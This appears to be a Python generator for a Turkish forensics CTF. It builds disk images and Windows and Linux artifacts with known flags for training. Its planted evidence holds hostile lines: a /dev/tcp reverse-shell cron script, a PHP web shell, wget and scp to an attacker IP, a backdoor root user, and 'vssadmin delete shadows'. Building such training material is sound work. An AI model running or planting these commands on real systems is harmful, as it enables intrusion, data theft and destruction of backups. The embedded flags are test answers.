"""Cevabı bilinen örnek imajlar üretir (root gerekir): sudo python3 tests/ornekler.py KLASOR"""
import base64
import codecs
import datetime as dt
import io
import os
import random
import shutil
import struct
import subprocess
import sys
import tempfile
import zipfile

import qrcode
from yapicilar import Evtx, Reg, cop, ft, gecmis, lnk, rot, u16, userassist, wtmp

R = random.Random(2026)
Z = dt.datetime(2026, 12, 21, 8, 15)
f = lambda ad: f"STMCTF{{{ad}}}"
T = lambda dk: Z + dt.timedelta(minutes=dk)


def sh(*k, girdi=None):
    r = subprocess.run(k, input=girdi, capture_output=True)
    if r.returncode:
        raise SystemExit(f"{k}: {r.stderr.decode()[-300:]}")
    return r.stdout


def cop_yazi(n=30):
    k = "toplantı saat rapor dosya liste öğrenci sınav program ders kitap plan hafta proje okul sınıf ödev tarih konu bölüm sayfa".split()
    return "\n".join(" ".join(R.choice(k) for _ in range(8)) for _ in range(n)) + "\n"


def qr(s):
    b = io.BytesIO()
    qrcode.make(s, box_size=6).get_image().convert("RGB").save(b, "PNG")
    return b.getvalue()


def zp(d, parola=None):
    if parola:
        k = tempfile.mkdtemp()
        for a, v in d.items():
            with open(os.path.join(k, a), "wb") as h:
                h.write(v if isinstance(v, bytes) else v.encode())
        subprocess.run(["7z", "a", "-tzip", f"-p{parola}", "c.zip", *d], cwd=k, capture_output=True, check=True)
        with open(os.path.join(k, "c.zip"), "rb") as h:
            return h.read()
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED) as z:
        for a, v in d.items():
            z.writestr(a, v)
    return b.getvalue()


class Disk:
    """Dosya sistemini bağlayıp içine yazar, siler, gerekirse ham baytlarla oynar."""

    def __init__(self, fs, mb=8, etiket="DISK"):
        self.fs, self.d = fs, tempfile.mkdtemp()
        self.y, self.m = os.path.join(self.d, "p.img"), os.path.join(self.d, "m")
        os.mkdir(self.m)
        with open(self.y, "wb") as h:
            h.truncate(mb << 20)
        {"fat": lambda: sh("mkfs.vfat", "-n", etiket[:11], self.y), "fat32": lambda: sh("mkfs.vfat", "-F", "32", "-n", etiket[:11], self.y), "ntfs": lambda: sh("mkfs.ntfs", "-q", "-F", "-L", etiket, self.y), "ext4": lambda: sh("mkfs.ext4", "-q", "-L", etiket, self.y)}[fs]()

    def __enter__(self):
        if self.fs[:3] == "fat":                        # mtools ile, bağlamadan
            return self
        sh(*(["ntfs-3g", "-o", "streams_interface=xattr", self.y, self.m] if self.fs == "ntfs" else ["mount", "-o", "loop", self.y, self.m]))
        return self

    def __exit__(self, *_):
        if self.fs[:3] == "fat":
            return
        subprocess.run(["sync"])
        sh("umount", self.m)

    def yaz(self, yol, v, z=None):
        if self.fs[:3] == "fat":
            k = os.path.dirname(yol)
            if k:
                subprocess.run(["mmd", "-i", self.y, "::" + k], capture_output=True)
            sh("mcopy", "-o", "-i", self.y, "-", "::" + yol, girdi=v if isinstance(v, bytes) else v.encode())
            return
        p = os.path.join(self.m, yol)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as h:
            h.write(v if isinstance(v, bytes) else v.encode())
            h.flush()
            os.fsync(h.fileno())
        if z:
            t = (z - dt.datetime(1970, 1, 1)).total_seconds()
            os.utime(p, (t, t))

    def sil(self, yol):
        if self.fs[:3] == "fat":
            sh("mdel", "-i", self.y, "::" + yol)
            return
        os.remove(os.path.join(self.m, yol))

    def oku(self):
        with open(self.y, "rb") as h:
            return h.read()


def bos_disk(fs="fat", mb=4, once=(), sil=(), sonra=(), etiket="USB"):
    """once: yazılacaklar, sil: silinecekler, sonra: silmeden sonra yazılacaklar"""
    d = Disk(fs, {"fat": 2, "ntfs": 3, "ext4": 4}[fs], etiket)      # küçük tut: depo şişmesin
    with d:
        for a, v in once:
            d.yaz(a, v)
    with d:
        for a in sil:
            d.sil(a)
    if sonra:
        with d:
            for a, v in sonra:
                d.yaz(a, v)
    return d.oku()


def mbr(parcalar, bosluk=2048, yaz=None):
    """[(tür, veri)] → bölüm tablolu disk"""
    b, t, k = bytearray(bosluk * 512), bytearray(512), bosluk
    for n, (tur, v) in enumerate(parcalar):
        struct.pack_into("<BBBBBBBBII", t, 446 + 16 * n, 0, 254, 255, 255, tur, 254, 255, 255, k, len(v) // 512)
        b += v
        k += len(v) // 512
        if n < len(parcalar) - 1:
            b += b"\0" * 1024 * 512
            k += 1024
    t[510:] = b"\x55\xaa"
    b[:512] = t
    return b


def gpt(parcalar):
    b = bytearray(2048 * 512)
    k, e = 2048, b""
    for ad, v in parcalar:
        e += bytes.fromhex("a2a0d0ebe5b9334487c068b6b72699c7") + R.randbytes(16) + struct.pack("<QQQ", k, k + len(v) // 512 - 1, 0) + u16(ad).ljust(72, b"\0")
        b += v
        k += len(v) // 512
    b += b"\0" * 40 * 512
    n = len(b) // 512
    e = e.ljust(16384, b"\0")
    import zlib

    def bas(yer, diger, tablo):
        h = b"EFI PART" + struct.pack("<IIIIQQQQ", 0x10000, 92, 0, 0, yer, diger, 34, n - 34) + R.randbytes(16) + struct.pack("<QIII", tablo, 128, 128, zlib.crc32(e))
        return (h[:16] + struct.pack("<I", zlib.crc32(h)) + h[20:]).ljust(512, b"\0")
    b[512:1024], b[1024:1024 + 16384] = bas(1, n - 1, 2), e
    b[(n - 33) * 512:(n - 1) * 512], b[(n - 1) * 512:] = e, bas(n - 1, 1, n - 33)
    t = bytearray(512)
    struct.pack_into("<BBBBBBBBII", t, 446, 0, 0, 2, 0, 0xEE, 255, 255, 255, 1, n - 1)
    t[510:] = b"\x55\xaa"
    b[:512] = t
    return b


O = {}


def ornek(son=".img"):
    def s(g):
        O[g.__name__] = (g, son)
        return g
    return s


@ornek()
def fat_silinen():
    return bos_disk(once=[("notlar.txt", cop_yazi()), ("gizli.txt", "bayrak: " + f("fat_silinen"))], sil=["gizli.txt"])


@ornek()
def fat_silinen_zip():
    return bos_disk(once=[("odev.txt", cop_yazi()), ("arsiv.zip", zp({"a.txt": f("fat_silinen_zip") + cop_yazi(50)}))], sil=["arsiv.zip"])


@ornek()
def fat_silinen_qr():
    return bos_disk(once=[("tatil.txt", cop_yazi()), ("foto.png", qr(f("fat_silinen_qr")))], sil=["foto.png"])


@ornek()
def bos_alan_base64():
    v = bytearray(bos_disk(once=[("a.txt", cop_yazi())]))
    k = 1_500_160
    s = base64.b64encode(("sunucu parolasi " + f("bos_alan_base64")).encode())
    v[k:k + len(s)] = s
    return v


@ornek()
def bos_alan_rot13():
    v = bytearray(bos_disk(once=[("a.txt", cop_yazi())]))
    s = codecs.encode(f("bos_alan_rot13"), "rot13").encode()
    v[1_400_320:1_400_320 + len(s)] = s
    return v


@ornek()
def bos_alan_png():
    """Dosya kaydı yok, resim boş alanda duruyor"""
    v = bytearray(bos_disk(once=[("a.txt", cop_yazi())]))
    p = qr(f("bos_alan_png"))
    v[1_048_576:1_048_576 + len(p)] = p
    return v


@ornek()
def dosya_sonu_boslugu():
    """Slack: dosyanın son kümesinde kalan yer"""
    v = bytearray(bos_disk(once=[("rapor.txt", "RAPORBASI" + cop_yazi(3))]))
    k = v.index(b"RAPORBASI") + 1600
    s = f("dosya_sonu_boslugu").encode()
    v[k:k + len(s)] = s
    return v


@ornek()
def bolum_tablosu_silinmis():
    b = mbr([(0x0C, bos_disk("fat", 4, [("x/flag.png", qr(f("bolum_tablosu_silinmis"))), ("a.txt", cop_yazi())]))])
    b[:512] = b"\0" * 512
    return b


@ornek()
def silinmis_bolum():
    """İkinci bölüm tablodan silinmiş"""
    b = mbr([(0x0C, bos_disk("fat", 3, [("a.txt", cop_yazi())])), (7, bos_disk("ntfs", 4, [("belge.zip", zp({"n.txt": f("silinmis_bolum")}))]))])
    b[462:478] = b"\0" * 16
    return b


@ornek()
def gpt_bozuk():
    b = gpt([("Veri", bos_disk("ntfs", 4, [("gorsel.png", qr(f("gpt_bozuk")))]))])
    b[:34 * 512] = b"\0" * 34 * 512
    return b


@ornek()
def onyukleme_bozuk():
    """NTFS önyükleme sektörü silinmiş, yedeği sonda duruyor"""
    p = bytearray(bos_disk("ntfs", 4, [("resim.png", qr(f("onyukleme_bozuk")))]))
    p[:512] = R.randbytes(512)
    return mbr([(7, bytes(p))])


@ornek()
def ntfs_ads():
    d = Disk("ntfs", 3)
    with d:
        d.yaz("Users/ayse/Desktop/liste.txt", cop_yazi())
        os.setxattr(os.path.join(d.m, "Users/ayse/Desktop/liste.txt"), "user.gizli.zip", zp({"f.txt": f("ntfs_ads")}))
    return d.oku()


@ornek()
def ntfs_silinen_kucuk():
    return bos_disk("ntfs", 4, [("a.txt", cop_yazi()), ("not.txt", base64.b64encode(f("ntfs_silinen_kucuk").encode()))], ["not.txt"])


@ornek()
def ext4_silinen():
    return bos_disk("ext4", 8, [("home/ali/a.txt", cop_yazi()), ("home/ali/sinav.png", qr(f("ext4_silinen")))], ["home/ali/sinav.png"])


@ornek()
def bash_parola():
    """Arşivin parolası komut geçmişinde"""
    return bos_disk("ext4", 8, [("home/ali/.bash_history", "ls\ncd Belgeler\nzip -P Karabuk1995 yedek.zip flag.txt\nrm flag.txt\n"), ("home/ali/Belgeler/yedek.zip", zp({"flag.txt": f("bash_parola")}, "Karabuk1995"))])


@ornek()
def uc_parca():
    p = f("uc_parca_birlesti")
    return bos_disk("fat", 4, [("bir.txt", "1. parca: " + p[:9]), ("iki.txt", "2. parca: " + p[9:17]), ("uc.txt", "3. parca: " + p[17:])], ["iki.txt"])


@ornek()
def bolumler_arasi():
    b = mbr([(0x0C, bos_disk("fat", 3, [("a.txt", cop_yazi())])), (0x0C, bos_disk("fat", 3, [("b.txt", cop_yazi())]))])
    s = u16(f("bolumler_arasi"))
    k = (2048 + 4096 + 500) * 512
    b[k:k + len(s)] = s
    return b


@ornek(".E01")
def e01_imaj():
    return bos_disk("ntfs", 4, [("Users/ayse/Documents/plan.docx.txt", cop_yazi()), ("Users/ayse/Pictures/p.png", qr(f("e01_imaj")))], ["Users/ayse/Pictures/p.png"])


@ornek(".vmdk")
def vmdk_imaj():
    return mbr([(0x83, bos_disk("ext4", 8, [("root/x.gz", __import__("gzip").compress(f("vmdk_imaj").encode()))]))])


@ornek(".qcow2")
def qcow2_imaj():
    return bos_disk("fat", 4, [("a.txt", base64.b32encode(f("qcow2_imaj").encode()))])


@ornek(".vdi")
def vdi_imaj():
    return bos_disk("ntfs", 4, [("a.bin", bytes(x ^ 0x5A for x in (cop_yazi() + f("vdi_imaj") + cop_yazi()).encode()))])


@ornek(".001")
def parcali_imaj():
    return bos_disk("fat", 4, [("a.txt", cop_yazi()), ("flag.png", qr(f("parcali_imaj")))])


@ornek(".zip")
def zip_icinde_imaj():
    return zp({"usb.dd": bytes(bos_disk("fat", 2, [("s.png", qr(f("zip_icinde_imaj")))], ["s.png"]))})


@ornek()
def yanlis_uzanti():
    return bos_disk("fat", 4, [("tatil.jpg", zp({"q.png": qr(f("yanlis_uzanti"))}))])


@ornek(".iso")
def iso_imaj():
    d = tempfile.mkdtemp()
    with open(os.path.join(d, "oku.txt"), "w") as h:
        h.write(cop_yazi())
    with open(os.path.join(d, "resim.png"), "wb") as h:
        h.write(qr(f("iso_imaj")))
    y = os.path.join(tempfile.mkdtemp(), "a.iso")
    sh("genisoimage", "-quiet", "-R", "-J", "-V", "SORU", "-o", y, d)
    with open(y, "rb") as h:
        return h.read()


@ornek(".db")
def silinen_kayit():
    """SQLite'ta silinmiş satır"""
    return gecmis([("https://www.google.com/search?q=hava+durumu", "hava durumu", Z)], sil=["https://ornek.org/?veri=" + base64.b64encode(f("silinen_kayit").encode()).decode()])


@ornek(".db")
def veritabani_resim():
    import sqlite3
    y = os.path.join(tempfile.mkdtemp(), "a.db")
    d = sqlite3.connect(y)
    d.execute("create table kullanicilar(id integer, ad text, foto blob)")
    d.execute("insert into kullanicilar values(1,'veli',?)", (qr("merhaba"),))
    d.execute("insert into kullanicilar values(2,'ayse',?)", (qr(f("veritabani_resim")),))
    d.commit()
    d.close()
    with open(y, "rb") as h:
        return h.read()


@ornek(".DAT")
def ntuser_run():
    return Reg({r"Software\Microsoft\Windows\CurrentVersion\Run": {"OneDrive": r"C:\Users\ayse\AppData\Local\Microsoft\OneDrive\OneDrive.exe", "Guncelle": "powershell -w hidden -enc " + base64.b64encode(u16(f"Write-Host '{f('ntuser_run')}'")).decode()}}, "NTUSER").v


@ornek(".evtx")
def powershell_olay():
    s = "Microsoft-Windows-PowerShell"
    k = "$a='" + base64.b64encode(f("powershell_olay").encode()).decode() + "'; [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a))"
    return Evtx([(4104, T(n), s, s + "/Operational", "OKUL-PC", {"MessageNumber": "1", "MessageTotal": "1", "ScriptBlockText": x, "ScriptBlockId": f"{{0000000{n}-0000-0000-0000-000000000000}}", "Path": ""}) for n, x in enumerate(("Get-Date", "whoami", k, "dir C:\\Users"))]).v


@ornek(".eml")
def eposta_eki_adli():
    from email.message import EmailMessage
    e = EmailMessage()
    e["From"], e["To"], e["Subject"], e["Date"] = "Muhasebe <muhasebe@kotu-site.ru>", "ayse@okul.example", "Fatura", "Mon, 21 Dec 2026 11:15:00 +0300"
    e.set_content("Fatura ektedir.\n")
    e.add_attachment(zp({"fatura.txt": f("eposta_eki_adli")}), maintype="application", subtype="zip", filename="fatura.zip")
    return bytes(e)


# ==================== vaka imajları: flag yok, sorular var ====================

EXE = b"MZ\x90\0\3\0\0\0\4\0\0\0\xff\xff\0\0" + b"\0" * 44 + b"\x80\0\0\0" + b"\0" * 64 + b"PE\0\0" + R.randbytes(4000)


def oku(y):
    with open(y, "rb") as h:
        return h.read()


def golge_kur(once, sonra, depo):
    """İki disk hâlinden gölge kopya: değişen 16 KB'lık blokların eskisi depo dosyasına, katalog ve liste onun önüne yazılır"""
    K, B = bytes.fromhex("6b87083876c1484eb7ae04046e6cc752"), 16384
    v, bas = bytearray(sonra), depo + B - 1 & ~(B - 1)
    fark = [k for k in range(0, len(v), B) if once[k:k + B] != sonra[k:k + B] and not bas <= k < bas + (2 << 20)]
    g, z = bytes(range(16)), 133_500_000_000_000_000
    h = lambda tur, yer, ust=0, boy=0: struct.pack("<16sIIQQQQ", K, 1, tur, ust, yer, 0, boy).ljust(128, b"\0")
    kat, lis, har, oz, alan, veri = (bas + k * B for k in range(6))
    v[0x1E00:0x1E80] = struct.pack("<16sIIQQQQQ", K, 1, 1, 0x1E00, 0x1E00, 0, kat, 0).ljust(128, b"\0")
    v[kat:kat + B] = (h(2, kat) + struct.pack("<QQ16sQQQ", 2, len(v), g, 1, 0x40, z).ljust(128, b"\0") + struct.pack("<QQ16sQQQQQQ", 3, lis, g, oz, alan, har, 0, 2 << 20, 0).ljust(128, b"\0")).ljust(B, b"\0")
    v[lis:lis + B] = (h(3, lis) + b"".join(struct.pack("<QQQII", k, n * B, veri + n * B, 0, 0) for n, k in enumerate(fark))).ljust(B, b"\0")
    v[har:har + B] = h(6, har).ljust(B, b"\0")
    v[oz:oz + B] = (h(4, oz, boy=B) + bytes(16) + g[::-1] + bytes(range(16, 32)) + struct.pack("<IIII", 9, 1, 0x420009, 0) + (struct.pack("<H", 14) + u16("PITO-PC")) * 2).ljust(B, b"\0")
    v[alan:alan + B] = (h(5, alan) + struct.pack("<QQQ", bas, 0, 2 << 20)).ljust(B, b"\0")
    for n, k in enumerate(fark):
        v[veri + n * B:veri + n * B + B] = once[k:k + B]
    assert veri + len(fark) * B <= bas + (2 << 20)
    return bytes(v)


@ornek()
def golge_kopya():
    d = Disk("ntfs", 7, "Veri")
    with d:
        d.yaz("depo.bin", b"D" * (2 << 20) + b"D" * 32768)
        d.yaz("Users/ayse/Documents/plan.txt", cop_yazi())
        d.yaz("Users/ayse/Documents/notlar.zip", zp({"not.txt": f("golge_kopya") + "\n" + cop_yazi()}))
    once = d.oku()
    with d:
        d.sil("Users/ayse/Documents/notlar.zip")
        d.yaz("Users/ayse/Documents/yeni.bin", "\n".join(map(str, range(100_000, 220_000))))
        d.yaz("Users/ayse/Documents/yeni2.bin", "\n".join(map(str, range(300_000, 420_000))))
    sonra = d.oku()
    return golge_kur(once, sonra, sonra.find(b"D" * 65536))


def nand_yap(v, sayfa, yedek, dilim=0, bas=0):
    """Okuyucunun yazdığı ham NAND dökümü: her sayfanın arkasında hata düzeltme baytları"""
    c = bytearray(os.urandom(bas))
    for k in range(0, len(v), sayfa):
        p = v[k:k + sayfa].ljust(sayfa, b"\xff")
        e = (lambda n: b"\xff" * n) if p.count(0xFF) == len(p) else os.urandom
        c += b"".join(p[j:j + 512] + e(dilim) for j in range(0, sayfa, 512)) + b"\xff" * (yedek - dilim * (sayfa // 512)) if dilim else p + b"\xff\xff" + e(yedek - 2)
    return bytes(c)


def cihaz_kok(ad):
    d = tempfile.mkdtemp()
    for y, x in {"etc/passwd": "root:x:0:0:root:/root:/bin/ash\n", "etc/config/wireless": "config wifi-iface\n\toption ssid 'kedi_ev'\n\toption key 'MamaSaati9'\n", "www/index.html": "<html><!-- " + base64.b64encode(f(ad).encode()).decode() + " -->" + "<p>kedi kamerasi ayarlari</p>\n" * 150 + "</html>\n", "www/hakkinda.txt": cop_yazi(200)}.items():
        os.makedirs(os.path.dirname(os.path.join(d, y)), exist_ok=True)
        with open(os.path.join(d, y), "w") as h:
            h.write(x)
    return d


@ornek(".bin")
def cihaz_squashfs():
    y = tempfile.mktemp()
    sh("mksquashfs", cihaz_kok("cihaz_squashfs"), y, "-quiet", "-no-progress")
    return os.urandom(65536) + oku(y)


@ornek(".bin")
def nand_ubifs():
    d = tempfile.mkdtemp()
    sh("mkfs.ubifs", "-r", cihaz_kok("nand_ubifs"), "-o", d + "/a", "-m", "2048", "-e", "126976", "-c", "40", "-x", "zlib", "-F", "-j", "512KiB")
    with open(d + "/c", "w") as h:
        h.write(f"[v]\nmode=ubi\nimage={d}/a\nvol_id=0\nvol_size=3MiB\nvol_type=dynamic\nvol_name=rootfs\n")
    sh("ubinize", "-o", d + "/u", "-p", "128KiB", "-m", "2048", d + "/c")
    return nand_yap(oku(d + "/u"), 2048, 64)


@ornek(".bin")
def nand_jffs2():
    y = tempfile.mktemp()
    sh("mkfs.jffs2", "-r", cihaz_kok("nand_jffs2"), "-o", y, "-e", "16KiB", "-l", "-p", "-n")
    return nand_yap(oku(y), 512, 16, bas=1031)


@ornek(".bin")
def esp32_ayarlari():
    """pip install esp-idf-nvs-partition-gen gerekir"""
    d = tempfile.mkdtemp()
    with open(d + "/a.csv", "w") as f:
        f.write("key,type,encoding,value\nwifi,namespace,,\nssid,data,string,PITO_Lab\npass,data,string,s1nif_Parola\nkanal,data,u8,6\ngizli,namespace,,\nanahtar,data,string,STMCTF{esp32_ayarlari}\n")
    sh("python3", "-m", "esp_idf_nvs_partition_gen", "generate", d + "/a.csv", d + "/n.bin", "0x6000")
    t = b"".join(struct.pack("<2sBBII16sI", b"\xaa\x50", *x, 0) for x in ((1, 2, 0x9000, 0x6000, b"nvs"), (1, 1, 0xF000, 0x1000, b"phy_init"), (0, 0, 0x10000, 0x10000, b"factory")))
    f = bytearray(b"\xff" * 0x20000)
    f[0x1000:0x1004] = f[0x10000:0x10004] = b"\xe9\x04\x02\x20"
    f[0x8000:0x8000 + len(t)] = t
    f[0x9000:0xF000] = oku(d + "/n.bin")
    return f


@ornek()
def vaka_windows():
    d = Disk("ntfs", 6, "Windows")
    with d:
        u = "Users/ayse/"
        d.yaz("Windows/System32/config/SYSTEM", Reg({"Select": {"Current": 1}, r"ControlSet001\Control\ComputerName\ComputerName": {"ComputerName": "MUHASEBE-PC"}, r"ControlSet001\Control\TimeZoneInformation": {"TimeZoneKeyName": "Turkey Standard Time", "ActiveTimeBias": (4, struct.pack("<i", -180))},
              r"ControlSet001\Control\Windows": {"ShutdownTime": (3, struct.pack("<Q", ft(T(400))))}, r"ControlSet001\Services\Tcpip\Parameters\Interfaces\{1}": {"DhcpIPAddress": "192.168.1.37", "DhcpNameServer": "192.168.1.1"},
              r"ControlSet001\Enum\USBSTOR\Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP\E0D55EA573C8F450&0": {"FriendlyName": "Kingston DataTraveler 3.0 USB Device"},
              r"ControlSet001\Enum\USBSTOR\Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP\E0D55EA573C8F450&0\Properties\{83da6326-97a6-4088-9453-a1923f573b29}\0064": {"": (3, struct.pack("<Q", ft(T(30))))},
              r"ControlSet001\Enum\USBSTOR\Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP\E0D55EA573C8F450&0\Properties\{83da6326-97a6-4088-9453-a1923f573b29}\0066": {"": (3, struct.pack("<Q", ft(T(95))))},
              r"MountedDevices": {r"\DosDevices\E:": (3, u16(r"_??_USBSTOR#Disk&Ven_Kingston&Prod_DataTraveler_3.0&Rev_PMAP#E0D55EA573C8F450&0#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}"))}}, "SYSTEM").v)
        d.yaz("Windows/System32/config/SOFTWARE", Reg({r"Microsoft\Windows NT\CurrentVersion": {"ProductName": "Windows 10 Pro", "CurrentBuild": "19045", "DisplayVersion": "22H2", "InstallDate": int(ft(dt.datetime(2026, 9, 1, 7, 0)) / 1e7 - 11644473600), "RegisteredOwner": "Ayse"}, r"Microsoft\Windows\CurrentVersion\Run": {"SecurityHealth": r"%windir%\system32\SecurityHealthSystray.exe"}, "Policies": {}, "Classes": {},
              r"Microsoft\Windows NT\CurrentVersion\ProfileList\S-1-5-21-1111-2222-3333-1001": {"ProfileImagePath": r"C:\Users\ayse"}, r"Microsoft\Windows\CurrentVersion\Uninstall\7-Zip": {"DisplayName": "7-Zip 24.08", "DisplayVersion": "24.08"}}, "SOFTWARE").v)
        ex = r"Software\Microsoft\Windows\CurrentVersion\Explorer"
        d.yaz(u + "NTUSER.DAT", Reg({r"Software\Microsoft\Windows\CurrentVersion\Run": {"Fatura": r"C:\Users\ayse\AppData\Roaming\svchost.exe"}, ex + r"\RunMRU": {"MRUList": "ba", "a": "notepad\\1", "b": "cmd /c net user destek Destek123 /add\\1"},
              ex + r"\UserAssist\{CEBFF5CD-ACE2-4F4F-9178-9926F41749EA}\Count": {rot(r"C:\Users\ayse\Downloads\fatura_aralik.pdf.exe"): userassist(2, T(41)), rot(r"C:\Program Files\7-Zip\7zFM.exe"): userassist(5, T(90))}}, "NTUSER").v)
        d.yaz(u + "AppData/Local/Google/Chrome/User Data/Default/History", gecmis([("https://www.google.com/search?q=dosya+nas%C4%B1l+kal%C4%B1c%C4%B1+silinir", "dosya nasıl kalıcı silinir - Google'da Ara", T(100)), ("https://posta.example.com/gelen", "Gelen kutusu", T(35)), ("http://fatura-odeme.kotu-site.ru/indir", "Fatura", T(38))],
              [(r"C:\Users\ayse\Downloads\fatura_aralik.pdf.exe", "http://fatura-odeme.kotu-site.ru/fatura_aralik.pdf.exe", T(39), len(EXE))]))
        d.yaz(u + "Downloads/fatura_aralik.pdf.exe", EXE, T(39))
        d.yaz(u + "AppData/Roaming/svchost.exe", EXE + b"\0", T(42))
        d.yaz(u + "AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt", "whoami\nipconfig /all\nInvoke-WebRequest http://203.0.113.50/arac.zip -OutFile C:\\Users\\Public\\arac.zip\nvssadmin delete shadows /all /quiet\n", T(60))
        d.yaz(u + "AppData/Roaming/Microsoft/Windows/Recent/maaslar.lnk", lnk(r"E:\maaslar_2026.xlsx", T(92), boy=48213), T(92))
        d.yaz(u + "Documents/butce.csv", "ay,tutar\nocak,1000\n", T(10))
        d.yaz(u + "Documents/musteri_listesi.txt", cop_yazi(20), T(12))
        d.yaz("$Recycle.Bin/S-1-5-21-1111-2222-3333-1001/$IAB12CD.docx", cop(r"C:\Users\ayse\Documents\istifa_mektubu.docx", 20480, T(110)), T(110))
        d.yaz("$Recycle.Bin/S-1-5-21-1111-2222-3333-1001/$RAB12CD.docx", zp({"word/document.xml": "<w:t>Istifa ediyorum</w:t>"}), T(110))
        g = "Microsoft-Windows-Security-Auditing"
        ol = [(4625, T(200) + dt.timedelta(seconds=3 * n), g, "Security", "MUHASEBE-PC", {"TargetUserName": R.choice(["administrator", "admin", "ayse"]), "TargetDomainName": "MUHASEBE-PC", "LogonType": "10", "IpAddress": "198.51.100.77", "SubStatus": "0xc000006a"}) for n in range(48)]
        ol += [(4624, T(203), g, "Security", "MUHASEBE-PC", {"TargetUserName": "ayse", "TargetDomainName": "MUHASEBE-PC", "LogonType": "10", "IpAddress": "198.51.100.77"}), (4720, T(206), g, "Security", "MUHASEBE-PC", {"TargetUserName": "destek", "TargetDomainName": "MUHASEBE-PC", "SubjectUserName": "ayse", "SubjectDomainName": "MUHASEBE-PC"}),
               (1102, T(215), "Microsoft-Windows-Eventlog", "Security", "MUHASEBE-PC", {"SubjectUserName": "ayse", "SubjectDomainName": "MUHASEBE-PC"})]
        d.yaz("Windows/System32/winevt/Logs/Security.evtx", Evtx(ol).v)
        d.yaz("Windows/System32/winevt/Logs/System.evtx", Evtx([(7045, T(208), "Service Control Manager", "System", "MUHASEBE-PC", {"ServiceName": "WinGuncelle", "ImagePath": r"C:\Users\Public\guncelle.exe", "ServiceType": "user mode service", "StartType": "auto start", "AccountName": "LocalSystem"})]).v)
    with d:
        d.sil("Users/ayse/Documents/musteri_listesi.txt")
    return mbr([(7, d.oku())])


@ornek()
def vaka_linux():
    d = Disk("ext4", 6, "rootfs")
    with d:
        for a, v in {
            "etc/hostname": "websunucu\n", "etc/os-release": 'NAME="Ubuntu"\nPRETTY_NAME="Ubuntu 22.04.4 LTS"\n', "etc/timezone": "Europe/Istanbul\n",
            "etc/passwd": "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nmehmet:x:1000:1000:Mehmet Kaya,,,:/home/mehmet:/bin/bash\nyedek:x:0:0::/home/yedek:/bin/bash\n",
            "etc/shadow": "root:*:20000:0:99999:7:::\nmehmet:$1$ab12cd34$" + sh("openssl", "passwd", "-1", "-salt", "ab12cd34", "galatasaray").decode().strip().split("$")[-1] + ":20600:0:99999:7:::\n",
            "etc/crontab": "17 * * * * root cd / && run-parts /etc/cron.hourly\n*/5 * * * * root /tmp/.x/guncelle.sh\n", "tmp/.x/guncelle.sh": "#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.66/4444 0>&1\n",
            "home/mehmet/.bash_history": "#1798000000\nsudo apt update\n#1798000100\ncd /var/www/html\n#1798000200\nwget http://203.0.113.66:8000/linpeas.sh\n#1798000300\nmysqldump -u root -pSql2026! musteriler > /tmp/dump.sql\n#1798000400\nscp /tmp/dump.sql kotu@203.0.113.66:/tmp/\n#1798000500\nhistory -c\n",
            "root/.ssh/authorized_keys": "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQ saldirgan@kali\n", "var/www/html/index.php": "<?php echo 'merhaba'; ?>\n", "var/www/html/uploads/kabuk.php": "<?php system($_GET['cmd']); ?>\n",
            "var/log/auth.log": "".join(f"Dec 21 03:{n // 60:02d}:{n % 60:02d} websunucu sshd[{900 + n}]: Failed password for mehmet from 203.0.113.66 port {40000 + n} ssh2\n" for n in range(90)) + "Dec 21 03:01:33 websunucu sshd[1200]: Accepted password for mehmet from 203.0.113.66 port 40999 ssh2\nDec 21 03:05:00 websunucu useradd[1300]: new user: name=yedek, UID=0, GID=0, home=/home/yedek\n",
            "var/log/apache2/access.log": "".join(f'10.0.0.{n % 9 + 2} - - [21/Dec/2026:02:{n:02d}:00 +0300] "GET /index.php HTTP/1.1" 200 512 "-" "Mozilla/5.0"\n' for n in range(40)) + '203.0.113.66 - - [21/Dec/2026:02:50:10 +0300] "POST /yukle.php HTTP/1.1" 200 31 "-" "curl/8.5.0"\n203.0.113.66 - - [21/Dec/2026:02:51:00 +0300] "GET /uploads/kabuk.php?cmd=id HTTP/1.1" 200 54 "-" "curl/8.5.0"\n',
        }.items():
            d.yaz(a, v, T(0))
        d.yaz("var/log/wtmp", wtmp([(2, "~", "reboot", "5.15.0-generic", T(-500)), (7, "pts/0", "mehmet", "203.0.113.66", T(60)), (7, "tty1", "root", "", T(-300))]), T(60))
    return d.oku()


def yaz(klasor):
    os.makedirs(klasor, exist_ok=True)
    c = []
    for ad, (g, son) in O.items():
        v, y = bytes(g()), os.path.join(klasor, ad + son)
        if son == ".E01":
            t = os.path.join(tempfile.mkdtemp(), "a.raw")
            with open(t, "wb") as h:
                h.write(v)
            sh("ewfacquire", "-u", "-c", "best", "-C", "2026-17", "-D", "Ofis diski", "-e", "Komiser Can", "-E", "01", "-N", "ornek", "-m", "fixed", "-M", "physical", "-t", y[:-4], t)
        elif son in (".vmdk", ".qcow2", ".vdi"):
            t = os.path.join(tempfile.mkdtemp(), "a.raw")
            with open(t, "wb") as h:
                h.write(v)
            sh("qemu-img", "convert", "-f", "raw", "-O", son[1:], t, y)
        elif son == ".001":
            n = 800_000
            for k in range(0, len(v), n):
                with open(y[:-3] + f"{k // n + 1:03d}", "wb") as h:
                    h.write(v[k:k + n])
        else:
            with open(y, "wb") as h:
                h.write(v)
        c.append(y)
    return c


if __name__ == "__main__":
    assert shutil
    print(len(yaz(sys.argv[1])), "örnek hazır")
